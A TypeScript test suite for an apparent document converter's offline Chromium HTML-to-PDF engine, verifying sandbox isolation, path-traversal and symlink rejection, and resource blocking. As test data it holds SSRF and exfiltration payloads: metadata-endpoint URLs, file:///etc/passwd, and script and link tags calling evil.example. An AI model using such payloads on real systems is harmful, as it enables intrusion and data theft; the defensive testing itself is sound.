import { execFileSync } from 'node:child_process';
import { chmodSync, existsSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { afterAll, afterEach, beforeAll, describe, expect, it, vi } from 'vitest';
import { PDFDocument, StandardFonts } from 'pdf-lib';
import {
  isChromeHtmlPdfAvailable,
  MAX_OFFLINE_HTML_BYTES,
  renderHtmlToPdfWithChromium,
} from '../src/lib/capture/website-capture';
import { convertDocument } from '../src/lib/conversions/document';
import { dispatchConversion } from '../src/lib/conversions/dispatch';
import { EngineNotOfferedError } from '../src/lib/conversions/engine-errors';
import { JOB_DEADLINE_AT } from '../src/lib/conversions/job-time';
import * as processSandbox from '../src/lib/security/process-sandbox';
import {
  ConversionFailedError,
  CpuTaskTimeoutError,
  EngineUnavailableError,
  PayloadLimitError,
  typedFailureOf,
  UnsupportedOptionError,
} from '../src/lib/types';
import { enginesForPair, installedEngineVersion, resetEngineVersionProbes, resolveEngineChoice } from '../src/worker/engine-registry';
import { runWithoutFileConfinement } from './helpers/unconfined-files';
import { skipUnless } from './helpers/strict-skip';

runWithoutFileConfinement();

const DRIVER = path.resolve(__dirname, '..', 'native', 'capture-website', 'capture.py');
const DRIVER_SOURCE = readFileSync(DRIVER, 'utf8');
const PYTHON = ['/usr/bin/python3', '/usr/local/bin/python3', '/opt/homebrew/bin/python3'].find((candidate) => existsSync(candidate));

let validTwoPagePdfBase64 = '';
let standInDir = '';
let standInDriver = '';

const OFFLINE_STAND_IN = `
import base64, json, os, sys, time

if len(sys.argv) >= 2 and sys.argv[1] == '--version':
    sys.stdout.write('Chromium 128.0.6613.138\\n')
    sys.exit(0)

request = json.load(open(sys.argv[1], 'r', encoding='utf-8'))
out_dir = os.path.dirname(os.path.abspath(sys.argv[1]))
out_path = os.path.join(out_dir, request['output'])
html_path = os.path.join(out_dir, request['inputFile'])
html_text = open(html_path, 'r', encoding='utf-8-sig').read()

def say(payload):
    sys.stdout.write(json.dumps(payload) + '\\n')
    sys.stdout.flush()

if 'TRIGGER_UNAVAILABLE' in html_text:
    say({'ok': False, 'code': 'engine_unavailable', 'detail': 'Qt WebEngine (Chromium) is not installed.'})
    sys.exit(0)
if 'TRIGGER_TIMEOUT' in html_text:
    say({'ok': False, 'code': 'timeout', 'detail': 'The page did not finish loading in time.'})
    sys.exit(0)
if 'TRIGGER_SLOW_SLEEP' in html_text:
    time.sleep(30)
    sys.exit(0)
if 'TRIGGER_OVERSIZE' in html_text:
    say({'ok': False, 'code': 'output_too_large', 'detail': 'PDF exceeded cap.'})
    sys.exit(0)
if 'TRIGGER_BIG_FILE' in html_text:
    with open(out_path, 'wb') as handle:
        handle.write(b'%PDF-1.7\\n' + b'0' * 8192)
    say({'ok': True, 'output': request['output'], 'title': 'Big', 'blocked': []})
    sys.exit(0)
if 'TRIGGER_BAD_MAGIC' in html_text:
    with open(out_path, 'wb') as handle:
        handle.write(b'<html>not-a-pdf</html>')
    say({'ok': True, 'output': request['output'], 'title': 'Bad', 'blocked': []})
    sys.exit(0)
if 'TRIGGER_SYMLINK' in html_text:
    secret = os.path.join(os.path.dirname(out_dir), 'worker-secret.txt')
    with open(secret, 'w', encoding='utf-8') as handle:
        handle.write('%PDF-1.7 leaked secret')
    os.symlink(secret, out_path)
    say({'ok': True, 'output': request['output'], 'title': 'Symlink', 'blocked': []})
    sys.exit(0)
if 'TRIGGER_CRASH' in html_text:
    sys.exit(9)

blocked = []
if 'https://169.254.169.254' in html_text:
    blocked.append('https://169.254.169.254/ssrf.png')
if 'file:///etc/passwd' in html_text:
    blocked.append('file:///etc/passwd')

pdf_bytes = base64.b64decode('__VALID_PDF_B64__')
if 'ECHO_REQUEST_MARKER' in html_text:
    meta_comment = ('\\n%REQ:' + json.dumps(request) + '\\n').encode('utf-8')
    pdf_bytes = pdf_bytes + meta_comment
with open(out_path, 'wb') as handle:
    handle.write(pdf_bytes)
say({'ok': True, 'output': request['output'], 'title': 'Rendered Title', 'blocked': blocked})
`;

beforeAll(async () => {
  const doc = await PDFDocument.create();
  const font = await doc.embedFont(StandardFonts.Helvetica);
  doc.addPage([400, 300]).drawText('Chromium Offline Page 1', { x: 20, y: 200, font, size: 16 });
  doc.addPage([400, 300]).drawText('Chromium Offline Page 2', { x: 20, y: 200, font, size: 16 });
  validTwoPagePdfBase64 = Buffer.from(await doc.save()).toString('base64');

  if (PYTHON !== undefined) {
    standInDir = mkdtempSync(path.join(os.tmpdir(), 'easyconvert-chrome-pdf-'));
    standInDriver = path.join(standInDir, 'capture.py');
    writeFileSync(standInDriver, OFFLINE_STAND_IN.replace('__VALID_PDF_B64__', validTwoPagePdfBase64), 'utf-8');
    chmodSync(standInDriver, 0o755);
  }
});

afterAll(() => {
  if (standInDir) rmSync(standInDir, { recursive: true, force: true });
});

afterEach(() => {
  vi.restoreAllMocks();
  vi.unstubAllEnvs();
  resetEngineVersionProbes();
});

function useOfflineStandIn(): void {
  vi.stubEnv('CAPTURE_WEBSITE_ENABLED', undefined as unknown as string);
  vi.stubEnv('CAPTURE_PYTHON_PATH', PYTHON as string);
  vi.stubEnv('CAPTURE_DRIVER_PATH', standInDriver);
  resetEngineVersionProbes();
}

describe('opt-in chrome engine registration and contract', () => {
  it('registers chrome as an opt-in non-default engine for html, htm, and xhtml to pdf only', () => {
    for (const src of ['html', 'htm', 'xhtml']) {
      const list = enginesForPair(src, 'pdf');
      expect(list[0]).toEqual({ id: 'libreoffice', default: true });
      expect(list).toContainEqual({ id: 'easyconvert', default: false });
      expect(list).toContainEqual({ id: 'chrome', default: false });
    }
    expect(enginesForPair('txt', 'pdf').map((e) => e.id)).not.toContain('chrome');
    expect(enginesForPair('docx', 'pdf').map((e) => e.id)).not.toContain('chrome');
    expect(enginesForPair('html', 'txt').map((e) => e.id)).not.toContain('chrome');
  });

  it('refuses engine=chrome for non-HTML pairs with EngineNotOfferedError (HTTP 422)', async () => {
    const err = await resolveEngineChoice('txt', 'pdf', { engine: 'chrome' }, { checkLocalInstall: false }).then(
      () => undefined,
      (caught: unknown) => caught
    );
    expect(err).toBeInstanceOf(EngineNotOfferedError);
    expect((err as EngineNotOfferedError).status).toBe(422);
    expect((err as EngineNotOfferedError).engines).toEqual(['easyconvert', 'libreoffice']);
  });

  it('probes chrome version through the capture driver --version flag', async () => {
    if (skipUnless('a Python 3 interpreter', PYTHON !== undefined)) return;
    useOfflineStandIn();
    expect(isChromeHtmlPdfAvailable()).toBe(true);
    expect(await installedEngineVersion('chrome')).toBe('128.0.6613.138');
  });
});

describe('native/capture-website/capture.py strict offline isolation', () => {
  it('pins offline Chromium settings: JS disabled by default, navigation guard, local/remote access off', () => {
    const offlineAttrsBlock = /if is_offline:\s*\n\s*web_attributes\.extend\(\(([\s\S]*?)\)\)/.exec(DRIVER_SOURCE)?.[1] ?? '';
    const offlineAttrs = [...offlineAttrsBlock.matchAll(/\('([^']+)',\s*([^)]+)\)/g)].map((m) => [m[1], m[2].trim()]);
    expect(offlineAttrs).toEqual([
      ['JavascriptEnabled', 'js_enabled'],
      ['LocalStorageEnabled', 'False'],
      ['HyperlinkAuditingEnabled', 'False'],
      ['AutoLoadIconsForPage', 'False'],
      ['WebGLEnabled', 'False'],
      ['AllowRunningInsecureContent', 'False'],
    ]);
    expect(DRIVER_SOURCE).toContain("js_enabled = bool(request.get('javascriptEnabled', False)) if is_offline else True");
    expect(DRIVER_SOURCE).toContain("('LocalContentCanAccessFileUrls', False)");
    expect(DRIVER_SOURCE).toContain("('LocalContentCanAccessRemoteUrls', False)");
    expect(DRIVER_SOURCE).toContain('def acceptNavigationRequest(self, url, nav_type, isMainFrame):');
    expect(DRIVER_SOURCE).toContain('--host-resolver-rules="MAP * ~NOTFOUND"');
  });

  it.skipIf(skipUnless('a Python 3 interpreter', PYTHON !== undefined))(
    'blocks SSRF URLs, file:// traversal/subresources, active data/javascript URIs, and symlink inputs in Python',
    () => {
      const pyScript = `
import importlib.util, os, sys, tempfile

spec = importlib.util.spec_from_file_location('capture_driver', sys.argv[1])
mod = importlib.util.module_from_spec(spec)
spec.loader.exec_module(mod)

flags = mod.offline_chromium_flags()
assert '--host-resolver-rules="MAP * ~NOTFOUND"' in flags
assert '--proxy-server=' not in flags
assert '--proxy-bypass-list=' not in flags
assert 'EXCLUDE 127.0.0.1' not in flags

with tempfile.TemporaryDirectory(prefix='offline-sec-') as td:
    staged = os.path.join(td, 'input.html')
    sibling = os.path.join(td, 'sibling.html')
    with open(staged, 'w', encoding='utf-8') as f:
        f.write('<h1>Hello</h1>')
    with open(sibling, 'w', encoding='utf-8') as f:
        f.write('<h1>Secret</h1>')

    resolved = mod.resolve_offline_input_file(td, 'input.html')
    assert resolved == os.path.realpath(staged)

    # Path traversal, absolute paths, NUL bytes, missing files, and symlinks must fail closed
    outside = os.path.join(os.path.dirname(td), 'outside-secret.html')
    with open(outside, 'w', encoding='utf-8') as f:
        f.write('secret')
    link_path = os.path.join(td, 'link.html')
    os.symlink(outside, link_path)
    try:
        for bad in ('../outside-secret.html', '/etc/passwd', 'sub/input.html', 'link.html', 'missing.html', '', '.', '..', 'a\\x00b.html', None, 123):
            try:
                mod.resolve_offline_input_file(td, bad)
            except ValueError:
                pass
            else:
                raise AssertionError('expected ValueError for inputFile=' + repr(bad))
    finally:
        os.unlink(outside)

    staged_url = 'file://' + resolved

    # Single staged file allowed ONLY as main-frame document
    assert mod.is_offline_request_allowed(staged_url, resolved, is_main_frame_document=True) is True
    assert mod.is_offline_request_allowed(staged_url, resolved, is_main_frame_document=False) is False

    # Passive inline data/about URLs allowed; active data/javascript blocked
    assert mod.is_offline_request_allowed('about:blank', resolved, False) is True
    assert mod.is_offline_request_allowed('data:image/png;base64,iVBORw0KGgo=', resolved, False) is True
    assert mod.is_offline_request_allowed('data:text/css;charset=utf-8,body{}', resolved, False) is True
    assert mod.is_offline_request_allowed('data:font/woff2;base64,AAAA', resolved, False) is True

    # Every external network URL, SSRF target, local file:// path, and active URI must be blocked
    blocked_urls = [
        'http://169.254.169.254/latest/meta-data/',
        'https://evil.example/exfil.png',
        'http://127.0.0.1:6379/',
        'http://[::1]:8080/',
        'http://localhost/admin',
        'ws://evil.example/socket',
        'wss://evil.example/socket',
        'ftp://evil.example/file',
        'file:///etc/passwd',
        'file://localhost/etc/passwd',
        'file://' + os.path.realpath(sibling),
        staged_url + '?query=1',
        staged_url + '#frag',
        'file://' + os.path.dirname(resolved) + '/../etc/passwd',
        'file://attacker.example/etc/passwd',
        'javascript:alert(1)',
        'data:text/html,<script>alert(1)</script>',
        'data:application/javascript,fetch("https://evil.example")',
        'blob:null/1234',
        'chrome://settings',
        'view-source:file:///etc/passwd',
        'filesystem:file:///temporary/a',
        'about:srcdoc',
        '',
    ]
    for target in blocked_urls:
        assert mod.is_offline_request_allowed(target, resolved, is_main_frame_document=True) is False, 'main allowed: ' + target
        assert mod.is_offline_request_allowed(target, resolved, is_main_frame_document=False) is False, 'sub allowed: ' + target

print('offline-sec-ok')
`;
      const out = execFileSync(PYTHON as string, ['-I', '-c', pyScript, DRIVER], { encoding: 'utf8' });
      expect(out.trim()).toBe('offline-sec-ok');
    }
  );
});

describe.skipIf(skipUnless('a Python 3 interpreter', PYTHON !== undefined))('offline Chromium HTML->PDF execution', () => {
  it('renders HTML to PDF via dispatchConversion with engine=chrome, strict offline sandbox, JS disabled, and blocked resource warnings', async () => {
    useOfflineStandIn();
    const execSpy = vi.spyOn(processSandbox, 'executeSandboxedBinary');
    const maliciousHtml = Buffer.from(
      '<!DOCTYPE html><html><head><title>Invoice</title>' +
        '<link rel="stylesheet" href="https://evil.example/exfil.css">' +
        '</head><body><!-- ECHO_REQUEST_MARKER -->' +
        '<img src="https://169.254.169.254/ssrf.png">' +
        '<iframe src="file:///etc/passwd"></iframe>' +
        '<script>fetch("https://evil.example/leak")</script>' +
        '<h1>Hello Offline Chromium</h1></body></html>',
      'utf-8'
    );

    const result = await dispatchConversion(
      maliciousHtml,
      'html',
      'pdf',
      {
        engine: 'chrome',
        orientation: 'landscape',
        margin: 'narrow',
        capture: { pdf: { paper: 'Letter', printBackground: false } },
      },
      'invoice.html'
    );

    expect(result.engine).toBe('chrome');
    expect(result.engineUsed).toBe('native-chrome');
    expect(result.engineVersion).toBe('128.0.6613.138');
    expect(result.mimeType).toBe('application/pdf');
    expect(result.filename).toBe('invoice.pdf');
    expect(result.buffer.subarray(0, 5).toString('latin1')).toBe('%PDF-');
    expect(result.metadata?.warnings).toEqual([
      '2 blocked external or local resource request(s) were refused during offline Chromium HTML rendering.',
    ]);

    const rawText = result.buffer.toString('utf-8');
    const marker = rawText.indexOf('%REQ:');
    expect(marker).toBeGreaterThan(-1);
    const sentRequest = JSON.parse(rawText.slice(marker + 5).trim()) as Record<string, unknown>;
    expect(sentRequest).toMatchObject({
      mode: 'offline_html',
      inputFile: 'input.html',
      format: 'pdf',
      javascriptEnabled: false,
      output: 'capture.pdf',
      pdf: { margin: 6, landscape: true, paper: 'Letter', printBackground: false },
    });
    expect(sentRequest).not.toHaveProperty('url');
    expect(sentRequest).not.toHaveProperty('proxySocket');
    expect(sentRequest).not.toHaveProperty('proxyPort');

    // Verify sandbox invocation used strict network isolation with NO loopback TCP relay.
    const renderCall = execSpy.mock.calls.find((call) => Array.isArray(call[1]) && call[1].some((arg) => arg.endsWith('request.json')));
    expect(renderCall).toBeDefined();
    const sandboxOpts = renderCall?.[2] as { networkIsolated?: boolean; allowLoopbackTcp?: boolean };
    expect(sandboxOpts.networkIsolated).toBe(true);
    expect(sandboxOpts.allowLoopbackTcp).toBe(false);
  });

  it('wires convertDocument directly when options.engine is chrome and supports PDF post-processing (pageRanges)', async () => {
    useOfflineStandIn();
    const result = await convertDocument(
      Buffer.from('<html><body><p>Direct document call</p></body></html>'),
      'html',
      'pdf',
      { engine: 'chrome', capture: { pdf: { pageRanges: '1', displayHeaderFooter: true } } },
      'report.html'
    );
    expect(result.mimeType).toBe('application/pdf');
    expect(result.filename).toBe('report.pdf');
    const parsed = await PDFDocument.load(result.buffer);
    expect(parsed.getPageCount()).toBe(1);
  });

  it('fails closed with EngineUnavailableError (503) without fallback when disabled, missing driver, or PyQt6 unavailable', async () => {
    const captureErr = async (promise: Promise<unknown>): Promise<unknown> => promise.then(() => undefined, (err: unknown) => err);
    useOfflineStandIn();
    // 1. Disabled via kill-switch
    vi.stubEnv('CAPTURE_WEBSITE_ENABLED', 'false');
    const disabledErr = await captureErr(
      dispatchConversion(Buffer.from('<p>hi</p>'), 'html', 'pdf', { engine: 'chrome' }, 'a.html')
    );
    expect(disabledErr).toBeInstanceOf(EngineUnavailableError);
    expect(typedFailureOf(disabledErr)).toEqual({ status: 503, code: 'engine_unavailable' });
    expect((disabledErr as EngineUnavailableError).engineName).toBe('Chromium');

    // 2. Missing driver binary
    vi.stubEnv('CAPTURE_WEBSITE_ENABLED', 'true');
    vi.stubEnv('CAPTURE_DRIVER_PATH', '/nonexistent/missing-driver.py');
    const missingErr = await captureErr(
      dispatchConversion(Buffer.from('<p>hi</p>'), 'html', 'pdf', { engine: 'chrome' }, 'a.html')
    );
    expect(missingErr).toBeInstanceOf(EngineUnavailableError);
    expect(typedFailureOf(missingErr)).toEqual({ status: 503, code: 'engine_unavailable' });
    expect((missingErr as EngineUnavailableError).engineName).toBe('Chromium');

    // 3. Driver reports PyQt6 / Chromium unavailable
    useOfflineStandIn();
    const noQtErr = await captureErr(
      dispatchConversion(Buffer.from('<p>TRIGGER_UNAVAILABLE</p>'), 'html', 'pdf', { engine: 'chrome' }, 'a.html')
    );
    expect(noQtErr).toBeInstanceOf(EngineUnavailableError);
    expect(typedFailureOf(noQtErr)).toEqual({ status: 503, code: 'engine_unavailable' });
    expect((noQtErr as EngineUnavailableError).engineName).toBe('Chromium');

    // 4. Default html->pdf without engine=chrome never invokes Chromium even when disabled
    vi.stubEnv('CAPTURE_WEBSITE_ENABLED', 'false');
    const defaultResult = await dispatchConversion(
      Buffer.from('<html><body><p>Default path stays non-chrome</p></body></html>'),
      'html',
      'pdf',
      {},
      'default.html'
    );
    expect(defaultResult.engine).not.toBe('chrome');
    expect(defaultResult.buffer.subarray(0, 5).toString('latin1')).toBe('%PDF-');
  });

  it('enforces hard bounds: HTML byte cap, PDF output byte cap, timeout, AbortSignal, job deadline, symlink output, bad magic', async () => {
    useOfflineStandIn();

    // HTML byte cap
    const hugeHtml = Buffer.alloc(MAX_OFFLINE_HTML_BYTES + 1, 0x41);
    await expect(
      renderHtmlToPdfWithChromium({ html: hugeHtml })
    ).rejects.toBeInstanceOf(PayloadLimitError);

    // Driver-reported output PDF cap
    await expect(
      renderHtmlToPdfWithChromium({ html: '<p>TRIGGER_OVERSIZE</p>' })
    ).rejects.toBeInstanceOf(PayloadLimitError);

    // File-size output PDF cap enforced by TypeScript reader
    await expect(
      renderHtmlToPdfWithChromium({ html: '<p>TRIGGER_BIG_FILE</p>', maxOutputBytes: 2048 })
    ).rejects.toBeInstanceOf(PayloadLimitError);

    // Symlink output attack blocked by O_NOFOLLOW
    await expect(
      renderHtmlToPdfWithChromium({ html: '<p>TRIGGER_SYMLINK</p>' })
    ).rejects.toThrow(/no file/i);

    // Invalid PDF magic bytes rejected
    await expect(
      renderHtmlToPdfWithChromium({ html: '<p>TRIGGER_BAD_MAGIC</p>' })
    ).rejects.toBeInstanceOf(ConversionFailedError);

    // Driver crash rejected
    await expect(
      renderHtmlToPdfWithChromium({ html: '<p>TRIGGER_CRASH</p>' })
    ).rejects.toBeInstanceOf(ConversionFailedError);

    // Driver timeout rejected with CpuTaskTimeoutError
    await expect(
      renderHtmlToPdfWithChromium({ html: '<p>TRIGGER_TIMEOUT</p>', timeoutMs: 2000 })
    ).rejects.toBeInstanceOf(CpuTaskTimeoutError);

    // Pre-aborted AbortSignal rejected before spawning
    const preAborted = new AbortController();
    preAborted.abort(new Error('already aborted'));
    await expect(
      renderHtmlToPdfWithChromium({ html: '<p>ok</p>', signal: preAborted.signal })
    ).rejects.toThrow('already aborted');

    // Mid-run AbortSignal terminates subprocess cleanly
    const liveAbort = new AbortController();
    setTimeout(() => liveAbort.abort(new Error('cancelled mid-render')), 100);
    await expect(
      renderHtmlToPdfWithChromium({ html: '<p>TRIGGER_SLOW_SLEEP</p>', signal: liveAbort.signal })
    ).rejects.toThrow('cancelled mid-render');

    // Job deadline clamps request timeoutMs sent to driver below the 60 s stage default
    const remainingBudgetMs = 15_000;
    const deadlineOpts = { [JOB_DEADLINE_AT]: Date.now() + remainingBudgetMs } as Record<PropertyKey, unknown>;
    const deadlineRes = await renderHtmlToPdfWithChromium({
      html: '<!-- ECHO_REQUEST_MARKER --><p>deadline</p>',
      options: deadlineOpts as never,
      timeoutMs: 60_000,
    });
    const reqJson = JSON.parse(deadlineRes.buffer.toString('utf-8').split('%REQ:')[1].trim()) as { timeoutMs: number };
    expect(reqJson.timeoutMs <= remainingBudgetMs && reqJson.timeoutMs > 0).toBe(true);

    // Malicious capture template option rejected fail-closed
    await expect(
      renderHtmlToPdfWithChromium({
        html: '<p>ok</p>',
        options: { capture: { pdf: { headerTemplate: '<script>alert(1)</script>' } } },
      })
    ).rejects.toBeInstanceOf(UnsupportedOptionError);
  });

  it('exercises the real native/capture-website/capture.py driver end-to-end (renders PDF with Qt WebEngine or fails closed 503 without it)', async () => {
    vi.stubEnv('CAPTURE_WEBSITE_ENABLED', 'true');
    vi.stubEnv('CAPTURE_PYTHON_PATH', PYTHON as string);
    vi.stubEnv('CAPTURE_DRIVER_PATH', DRIVER);
    resetEngineVersionProbes();

    let hasQt = false;
    try {
      execFileSync(PYTHON as string, ['-I', '-c', 'import PyQt6.QtWebEngineCore'], { stdio: 'ignore', timeout: 5000 });
      hasQt = true;
    } catch {
      hasQt = false;
    }

    const html = Buffer.from('<!DOCTYPE html><html><body><h1>Real Driver Check</h1><img src="https://169.254.169.254/blocked.png"></body></html>');
    if (hasQt) {
      const res = await dispatchConversion(html, 'html', 'pdf', { engine: 'chrome' }, 'real.html');
      expect(res.engine).toBe('chrome');
      expect(res.engineUsed).toBe('native-chrome');
      expect(res.buffer.subarray(0, 5).toString('latin1')).toBe('%PDF-');
    } else {
      await expect(
        dispatchConversion(html, 'html', 'pdf', { engine: 'chrome' }, 'real.html')
      ).rejects.toBeInstanceOf(EngineUnavailableError);
    }
  });
});
